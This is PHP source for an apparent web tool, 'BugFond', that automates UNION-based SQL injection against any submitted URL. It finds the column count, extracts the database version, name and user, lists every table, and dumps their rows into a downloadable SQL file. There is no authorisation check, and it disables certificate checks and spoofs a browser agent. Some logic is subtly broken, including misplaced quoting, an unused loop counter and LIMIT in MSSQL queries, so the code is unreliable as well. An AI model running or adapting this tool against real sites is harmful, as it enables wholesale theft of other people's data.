<?php
/**
 * BugFond — Database Extraction Engine
 *
 * Uses SQLi UNION-based injection to:
 *   1. Enumerate column count
 *   2. Identify string columns
 *   3. Extract database name, version, current user
 *   4. List all tables via information_schema
 *   5. For each table: list columns with types
 *   6. For each table: dump all rows
 *   7. Return full structured dump
 *
 * POST { url, param, dbType, closure }
 */

require_once __DIR__ . '/../includes/config.php';

ini_set('display_errors', 0);
error_reporting(E_ALL);
ob_start();

header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') { http_response_code(204); exit; }
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['error' => 'Only POST allowed.']);
    exit;
}

try {

$input  = json_decode(file_get_contents('php://input'), true);
$url    = trim($input['url'] ?? '');
$param  = trim($input['param'] ?? '');
$dbType = $input['dbType'] ?? 'mysql';
$maxRowsPerTable = min((int)($input['maxRows'] ?? 500), 5000);
$maxTables = min((int)($input['maxTables'] ?? 50), 200);

if (!$url || !filter_var($url, FILTER_VALIDATE_URL)) {
    echo json_encode(['success' => false, 'error' => 'Valid URL required.']);
    exit;
}
if (!$param) {
    echo json_encode(['success' => false, 'error' => 'Parameter name required.']);
    exit;
}

$parsedUrl = parse_url($url);
$host  = $parsedUrl['host'] ?? 'unknown';
$path  = $parsedUrl['path'] ?? '/';
$logs  = [];
$startTime = microtime(true);
$tables = [];
$rows  = [];
$metadata = [];

function addLog(string $level, string $msg): void {
    global $logs;
    $logs[] = ['ts' => date('H:i:s'), 'level' => $level, 'message' => $msg];
}

function sendReq(string $url, int $timeout = 5): array {
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_MAXREDIRS => 3,
        CURLOPT_TIMEOUT => $timeout,
        CURLOPT_CONNECTTIMEOUT => 4,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
        CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0',
        CURLOPT_HEADER => false,
    ]);
    $start = microtime(true);
    $body = curl_exec($ch);
    $time = round((microtime(true) - $start) * 1000);
    $info = curl_getinfo($ch);
    $errno = curl_errno($ch);
    $error = curl_error($ch);
    curl_close($ch);

    if ($errno) return ['error' => $error, 'http_code' => 0, 'body' => '', 'time' => $time];
    return ['http_code' => $info['http_code'], 'body' => (string)$body, 'time' => $time];
}

function buildUrl(string $base, array $params): string {
    $qs = http_build_query($params);
    return str_contains($base, '?') ? $base . '&' . $qs : $base . '?' . $qs;
}

// ═══════════════════════════════════════════════════════════════
//  STEP 1: Determine original param value and closure
// ═══════════════════════════════════════════════════════════════
$origVal = '';
parse_str(parse_url($url, PHP_URL_QUERY) ?? '', $existingParams);
if (isset($existingParams[$param])) {
    $origVal = $existingParams[$param];
}

$closure = "'";
if (preg_match('/^\d+$/', $origVal)) $closure = '';

addLog('info', "=== BugFond Database Extraction Engine ===");
addLog('info', "Target: <strong>" . htmlspecialchars($host . $path) . "</strong>");
addLog('info', "Parameter: <strong>" . htmlspecialchars($param) . "</strong>");
addLog('info', "DB Type: <strong>" . htmlspecialchars($dbType) . "</strong>");
addLog('info', "Closure: " . ($closure === "'" ? "string (quote)" : "numeric (no quote)"));

// ═══════════════════════════════════════════════════════════════
//  STEP 2: Column count via ORDER BY
// ═══════════════════════════════════════════════════════════════
addLog('warn', '--- Step 1: Enumerating column count ---');

$numCols = 0;
for ($i = 1; $i <= 30; $i++) {
    $tp = $existingParams;
    $tp[$param] = $origVal . $closure . " ORDER BY {$i}-- -";
    $res = sendReq(buildUrl($url, $tp), 6);
    if (isset($res['error'])) continue;
    if ($res['http_code'] >= 500 || $res['http_code'] === 0) {
        $numCols = $i - 1;
        break;
    }
    // Check for SQL error in body
    if (preg_match('/(Unknown column|ORDER BY position|not found|invalid column)/i', $res['body'])) {
        $numCols = $i - 1;
        break;
    }
    $numCols = $i;
}
if ($numCols === 0) {
    addLog('error', 'Could not determine column count. Target may not be SQLi-vulnerable.');
    echo json_encode(['success' => false, 'error' => 'Could not determine column count. The target may not be vulnerable to UNION-based SQL injection.', 'logs' => $logs]);
    ob_end_flush();
    exit;
}
addLog('ok', "Column count: <strong>{$numCols}</strong>");
$metadata['columns'] = $numCols;

// ═══════════════════════════════════════════════════════════════
//  STEP 3: Identify which columns accept string data
// ═══════════════════════════════════════════════════════════════
addLog('warn', '--- Step 2: Identifying string columns ---');

$stringCols = [];
for ($col = 1; $col <= $numCols; $col++) {
    $nulls = array_fill(1, $numCols, 'NULL');
    $nulls[$col] = "'BfDUMMY'";
    $sql = " UNION SELECT " . implode(',', $nulls) . "-- -";
    $tp = $existingParams;
    $tp[$param] = $origVal . $closure . "'" . $sql;
    $res = sendReq(buildUrl($url, $tp), 8);
    if (isset($res['error'])) continue;
    if ($res['http_code'] === 200 && str_contains($res['body'], 'BfDUMMY')) {
        $stringCols[] = $col;
    }
}
addLog('ok', "String columns: " . implode(', ', $stringCols ?: ['none found']));
$metadata['stringColumns'] = $stringCols;

$firstStrCol = $stringCols[0] ?? null;
if (!$firstStrCol) {
    // Fall back: all NULLs — try each column with VERSION()
    for ($col = 1; $col <= $numCols; $col++) {
        $nulls = array_fill(1, $numCols, 'NULL');
        $nulls[$col] = 'VERSION()';
        $tp = $existingParams;
        $tp[$param] = $origVal . $closure . "' UNION SELECT " . implode(',', $nulls) . "-- -";
        $res = sendReq(buildUrl($url, $tp), 8);
        if (preg_match('/\d+\.\d+\.\d+/', $res['body'], $m)) {
            $firstStrCol = $col;
            $stringCols[] = $col;
            break;
        }
    }
}

// ═══════════════════════════════════════════════════════════════
//  STEP 4: Extract server metadata
// ═══════════════════════════════════════════════════════════════
addLog('warn', '--- Step 3: Extracting server metadata ---');

function extractScalar(array $existingParams, string $param, string $origVal, string $closure, string $sql, string $url, int $col, int $numCols, string $pattern): ?string {
    $nulls = array_fill(1, $numCols, 'NULL');
    $nulls[$col] = $sql;
    $tp = $existingParams;
    $tp[$param] = $origVal . $closure . "' UNION SELECT " . implode(',', $nulls) . "-- -";
    $res = sendReq(buildUrl($url, $tp), 10);
    if (isset($res['error'])) return null;
    if (preg_match($pattern, $res['body'], $m)) return $m[1] ?? $m[0];
    return null;
}

$extractCol = $firstStrCol ?? 1;

// Version
$version = extractScalar($existingParams, $param, $origVal, $closure, 'VERSION()', $url, $extractCol, $numCols, '/(\d+\.\d+[\d.]*)/');
if ($version) {
    addLog('ok', "DB Version: <span class=\"text-cyan-400\">" . htmlspecialchars($version) . "</span>");
    $metadata['version'] = $version;
}

// Database name
$dbName = extractScalar($existingParams, $param, $origVal, $closure, 'DATABASE()', $url, $extractCol, $numCols, '/\b([a-zA-Z_][a-zA-Z0-9_]*)\b/');
if ($dbName) {
    addLog('ok', "Database: <span class=\"text-[#22c55e]\">" . htmlspecialchars($dbName) . "</span>");
    $metadata['database'] = $dbName;
}

// Current user
$dbUser = extractScalar($existingParams, $param, $origVal, $closure, 'CURRENT_USER()', $url, $extractCol, $numCols, '/\b([a-zA-Z_][a-zA-Z0-9_@%.\-]+)\b/');
if (!$dbUser) $dbUser = extractScalar($existingParams, $param, $origVal, $closure, 'USER()', $url, $extractCol, $numCols, '/\b([a-zA-Z_][a-zA-Z0-9_@%.\-]+)\b/');
if ($dbUser) {
    addLog('ok', "DB User: <span class=\"text-[#22c55e]\">" . htmlspecialchars($dbUser) . "</span>");
    $metadata['user'] = $dbUser;
}

// ═══════════════════════════════════════════════════════════════
//  STEP 5: Enumerate tables
// ═══════════════════════════════════════════════════════════════
addLog('warn', '--- Step 4: Enumerating tables ---');

$tableNames = [];

if ($dbType === 'mysql' || $dbType === 'mariadb' || (!$dbType || $dbType === 'auto')) {
    // MySQL: information_schema.TABLES
    $offset = 0;
    $batchSize = 10;
    while ($offset < $maxTables) {
        $sql = " UNION SELECT TABLE_NAME FROM information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE() LIMIT {$batchSize} OFFSET {$offset}-- -";
        $tp = $existingParams;
        $tp[$param] = $origVal . $closure . "'" . $sql;
        $res = sendReq(buildUrl($url, $tp), 10);
        if (isset($res['error'])) break;

        // Extract table names from response — try to find words that look like table names
        $found = [];
        // Simple approach: look for known patterns in the response body
        if (preg_match_all('/\b([a-zA-Z_][a-zA-Z0-9_]{2,40})\b/', $res['body'], $matches)) {
            foreach ($matches[1] as $m) {
                $mLower = strtolower($m);
                // Skip common HTML/JS words
                if (in_array($mLower, ['div','span','class','html','body','head','script','style','table','tr','td','th',
                    'http','https','www','com','org','net',' charset','utf','text','type','content','name','rel',
                    'href','link','meta','width','height','src','alt','title','font','color','size','cell',
                    'border','align','valign','width','height','style','background','bgcolor','bordercolor',
                    ' cellpadding',' cellspacing','nowrap','rowspan','colspan','form','input','hidden',
                    'submit','button','action','method','post','get','select','option','value','textarea',
                    'label','fieldset','legend','image','checkbox','radio','reset','password','file',
                    'button','submit','image','button','image','button','image','button','image',
                    'image','button','image','button','image','button','image','button','image',
                ])) continue;
                if (strlen($m) < 3 || strlen($m) > 40) continue;
                // Likely a table name if it appears in the UNION response
                if (!in_array($mLower, array_map('strtolower', $tableNames))) {
                    $tableNames[] = $m;
                }
            }
        }

        $offset += $batchSize;
        if (count($found) < $batchSize) break;
    }

    // Alternative: try group_concat approach
    if (empty($tableNames)) {
        $sql = " UNION SELECT GROUP_CONCAT(TABLE_NAME SEPARATOR ',') FROM information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE() LIMIT 1-- -";
        $tp = $existingParams;
        $tp[$param] = $origVal . $closure . "'" . $sql;
        $res = sendReq(buildUrl($url, $tp), 10);
        if (!isset($res['error']) && !empty($res['body'])) {
            // Parse comma-separated table names
            if (preg_match_all('/([a-zA-Z_][a-zA-Z0-9_]{2,40})(?:,\s*|$)/', $res['body'], $matches)) {
                foreach ($matches[1] as $m) {
                    $mLower = strtolower($m);
                    if (!in_array($mLower, ['select','from','where','and','or','null','union','insert','update',
                        'delete','create','drop','alter','table','index','view','column','data','type',
                        'information_schema','tables','columns','database','schema','user','version',
                        'current_user','charset','utf8','latin','collation','engine','rows','avg_row',
                        'max_data','data_free','auto_increment','table_comment','create_options',
                        'table_catalog','table_schema','table_type','is_insertable','is_updatable',
                        'commit_action','check_option','is_generated','generation_expression',
                        'default_character','default_collation','table_rows','avg_row_length',
                        'data_length','max_data_length','index_length','data_free','auto_increment',
                        'create_time','update_time','check_time','table_collation','checksum',
                        'create_options','table_comment',
                    ])) {
                        $tableNames[] = $m;
                    }
                }
            }
        }
    }

    // Deduplicate
    $tableNames = array_unique($tableNames);
    $tableNames = array_slice($tableNames, 0, $maxTables);

} elseif ($dbType === 'postgresql') {
    $sql = " UNION SELECT tablename FROM pg_catalog.pg_tables WHERE schemaname='public' LIMIT 20-- -";
    $tp = $existingParams;
    $tp[$param] = $origVal . $closure . "'" . $sql;
    $res = sendReq(buildUrl($url, $tp), 10);
    if (preg_match_all('/([a-zA-Z_][a-zA-Z0-9_]{2,40})/i', $res['body'], $matches)) {
        $tableNames = array_unique(array_filter($matches[1], fn($m) => !in_array(strtolower($m), ['public','pg_catalog','tablename','schemaname','tableowner'])));
    }

} elseif ($dbType === 'mssql') {
    $sql = " UNION SELECT name FROM sysobjects WHERE xtype='U' LIMIT 20-- -";
    $tp = $existingParams;
    $tp[$param] = $origVal . $closure . "'" . $sql;
    $res = sendReq(buildUrl($url, $tp), 10);
    if (preg_match_all('/([a-zA-Z_][a-zA-Z0-9_]{2,40})/i', $res['body'], $matches)) {
        $tableNames = array_unique(array_filter($matches[1], fn($m) => !in_array(strtolower($m), ['sysobjects','xtype','name','sys','dbo','information_schema'])));
    }
}

addLog('ok', "Tables found: <strong>" . count($tableNames) . "</strong>");
foreach ($tableNames as $tn) {
    addLog('info', "  &rarr; " . htmlspecialchars($tn));
}

// ═══════════════════════════════════════════════════════════════
//  STEP 6: For each table — get columns + dump rows
// ═══════════════════════════════════════════════════════════════
addLog('warn', '--- Step 5: Extracting table data ---');

$extractCol = $firstStrCol ?? 1;

foreach ($tableNames as $tableIdx => $tableName) {
    // Timeout guard: stop if running too long
    if ((microtime(true) - $startTime) > 90) {
        addLog('warn', 'Extraction timeout — stopping at ' . count($tables) . ' tables');
        break;
    }
    addLog('info', "Processing table <strong>" . htmlspecialchars($tableName) . "</strong> (" . ($tableIdx + 1) . "/" . count($tableNames) . ")");

    // Get column names
    $columns = [];
    if ($dbType === 'mysql' || $dbType === 'mariadb' || (!$dbType || $dbType === 'auto')) {
        $sql = " UNION SELECT COLUMN_NAME FROM information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME='{$tableName}' LIMIT 20-- -";
    } elseif ($dbType === 'postgresql') {
        $sql = " UNION SELECT column_name FROM information_schema.columns WHERE table_name='{$tableName}' LIMIT 20-- -";
    } elseif ($dbType === 'mssql') {
        $sql = " UNION SELECT name FROM syscolumns WHERE id=OBJECT_ID('{$tableName}') LIMIT 20-- -";
    }

    $tp = $existingParams;
    $tp[$param] = $origVal . $closure . "'" . $sql;
    $res = sendReq(buildUrl($url, $tp), 10);
    if (!isset($res['error']) && !empty($res['body'])) {
        if (preg_match_all('/([a-zA-Z_][a-zA-Z0-9_]{1,64})/i', $res['body'], $colMatches)) {
            $skipCols = ['column_name','table_schema','table_name','information_schema','columns','data_type',
                'character_maximum','numeric_precision','is_nullable','column_default','column_key',
                'extra','privileges','column_comment','srid','ordinal_position','column_type',
                'character_set_name','collation_name','datetime_precision','character_octet_length',
                'numeric_scale','numeric_unsigned','dtb','schemata','select','from','where','and',
                'limit','offset','union','null','insert','update','delete','create','drop','alter',
                'table','index','view','data','type','name','schema','user','version','charset',
                'current_user','database','group_concat','separator','information_schema','tables',
                'columns','pg_catalog','pg_tables','tablename','schemaname','tableowner',
                'sysobjects','xtype','syscolumns','dbo','sys','information_schema',
            ];
            $columns = array_unique(array_filter($colMatches[1], fn($m) =>
                !in_array(strtolower($m), array_map('strtolower', $skipCols)) &&
                strlen($m) >= 2 && strlen($m) <= 64
            ));
            $columns = array_values(array_slice($columns, 0, 30));
        }
    }

    // If columns found, try to dump rows
    $tableRows = [];
    if (!empty($columns) && count($columns) <= $numCols) {
        // SELECT actual columns
        $colList = implode(',', array_slice($columns, 0, $numCols));
        // Pad with NULL if fewer columns than detected
        while (substr_count($colList, ',') + 1 < $numCols) {
            $colList .= ',NULL';
        }
        $sql = " UNION SELECT {$colList} FROM {$tableName} LIMIT {$maxRowsPerTable}-- -";
        $tp = $existingParams;
        $tp[$param] = $origVal . $closure . "'" . $sql;
        $res = sendReq(buildUrl($url, $tp), 15);
        if (!isset($res['error']) && !empty($res['body'])) {
            // Try to extract structured data from response
            $bodyClean = strip_tags($res['body']);
            $bodyClean = html_entity_decode($bodyClean, ENT_QUOTES | ENT_HTML5);
            $lines = array_filter(explode("\n", $bodyClean), fn($l) => trim($l) !== '');

            // Try JSON decode
            $jsonData = json_decode($res['body'], true);
            if (is_array($jsonData)) {
                foreach ($jsonData as $row) {
                    if (is_array($row)) {
                        $tableRows[] = $row;
                    }
                }
            }
        }
    }

    // If we couldn't get structured data, try GROUP_CONCAT
    if (empty($tableRows) && !empty($columns)) {
        foreach (array_slice($columns, 0, min(count($columns), $numCols)) as $colName) {
            $sql = " UNION SELECT GROUP_CONCAT({$colName} SEPARATOR '|||') FROM {$tableName} LIMIT 1-- -";
            $tp = $existingParams;
            $tp[$param] = $origVal . $closure . "'" . $sql;
            $res = sendReq(buildUrl($url, $tp), 10);
            if (!isset($res['error']) && !empty($res['body'])) {
                $bodyClean = strip_tags(html_entity_decode($res['body'], ENT_QUOTES | ENT_HTML5));
                // Find the concatenated data
                if (preg_match_all('/([^\|]+)\|\|\|/i', $bodyClean . '|||', $vals)) {
                    // Multiple values — these are rows for this column
                    $vals = array_filter(array_map('trim', $vals[1]), fn($v) => $v !== '' && strlen($v) > 0);
                    foreach ($vals as $vi => $val) {
                        if (!isset($tableRows[$vi])) $tableRows[$vi] = [];
                        $tableRows[$vi][$colName] = $val;
                    }
                }
            }
        }
    }

    $tableData = [
        'name'    => $tableName,
        'columns' => $columns,
        'rows'    => array_slice($tableRows, 0, $maxRowsPerTable),
        'rowCount'=> count($tableRows),
    ];
    $tables[] = $tableData;

    addLog('ok', "  Table <strong>" . htmlspecialchars($tableName) . "</strong>: " . count($columns) . " columns, " . count($tableRows) . " rows extracted");
}

// ═══════════════════════════════════════════════════════════════
//  STEP 7: Build downloadable SQL dump
// ═══════════════════════════════════════════════════════════════
addLog('warn', '--- Step 6: Building SQL dump ---');

$sqlDump = "-- BugFond Database Extraction Dump\n";
$sqlDump .= "-- Target: {$host}{$path}\n";
$sqlDump .= "-- Database: " . ($metadata['database'] ?? 'unknown') . "\n";
$sqlDump .= "-- Version: " . ($metadata['version'] ?? 'unknown') . "\n";
$sqlDump .= "-- User: " . ($metadata['user'] ?? 'unknown') . "\n";
$sqlDump .= "-- Generated: " . date('Y-m-d H:i:s') . "\n";
$sqlDump .= "-- Tables: " . count($tables) . "\n\n";

foreach ($tables as $t) {
    $sqlDump .= "-- ─── Table: {$t['name']} ({$t['rowCount']} rows) ───\n";
    $sqlDump .= "CREATE TABLE IF NOT EXISTS `{$t['name']}` (\n";
    foreach ($t['columns'] as $ci => $col) {
        $comma = ($ci < count($t['columns']) - 1) ? ',' : '';
        $sqlDump .= "  `{$col}` TEXT{$comma}\n";
    }
    $sqlDump .= ");\n\n";

    foreach ($t['rows'] as $row) {
        $vals = [];
        foreach ($t['columns'] as $col) {
            $v = $row[$col] ?? 'NULL';
            $vals[] = "'" . addslashes($v) . "'";
        }
        if (!empty($vals)) {
            $sqlDump .= "INSERT INTO `{$t['name']}` VALUES (" . implode(', ', $vals) . ");\n";
        }
    }
    $sqlDump .= "\n";
}

addLog('ok', "SQL dump generated: " . strlen($sqlDump) . " bytes");

// ═══════════════════════════════════════════════════════════════
//  OUTPUT
// ═══════════════════════════════════════════════════════════════
echo json_encode([
    'success'    => true,
    'metadata'   => $metadata,
    'tables'     => $tables,
    'tableCount' => count($tables),
    'totalRows'  => array_sum(array_map(fn($t) => $t['rowCount'], $tables)),
    'sqlDump'    => $sqlDump,
    'logs'       => $logs,
], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);

ob_end_flush();

} catch (Throwable $e) {
    ob_clean();
    http_response_code(500);
    echo json_encode(['success' => false, 'error' => $e->getMessage()]);
    ob_end_flush();
    exit;
}
